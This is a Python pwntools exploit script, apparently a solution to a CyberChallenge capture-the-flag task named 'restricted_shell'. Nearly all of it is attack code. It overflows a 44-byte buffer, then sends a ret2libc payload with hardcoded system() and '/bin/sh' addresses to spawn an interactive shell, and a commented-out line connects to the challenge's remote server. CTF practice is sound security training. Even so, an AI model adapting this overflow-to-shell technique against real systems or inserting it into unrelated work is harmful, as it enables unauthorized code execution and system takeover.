#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template restricted_shell
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'restricted_shell')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX unknown - GNU_STACK missing
# PIE:        No PIE (0x8048000)
# Stack:      Executable
# RWX:        Has RWX segments
# Stripped:   No

offset = 44

# gets_plt_addr = 0x080483b0
# gets_got_addr = 0x804a014

# printf_plt_addr = 0x080483a0
# printf_got_addr = 0x804a010

# strcmp_plt_addr = 0x08048390
# strcmp_got_addr = 0x804a00c



bin_sh_addr = 0xf7f32140

system_addr = 0xf7db6f40

payload = flat(
    b"A"*offset,
    p32(system_addr),
    0x0,
    p32(bin_sh_addr)
)

io = start()

# io = remote("shell.challs.cyberchallenge.it", 9123)

io.sendlineafter(b"restricted-shell c:\ > ", payload)


io.interactive()

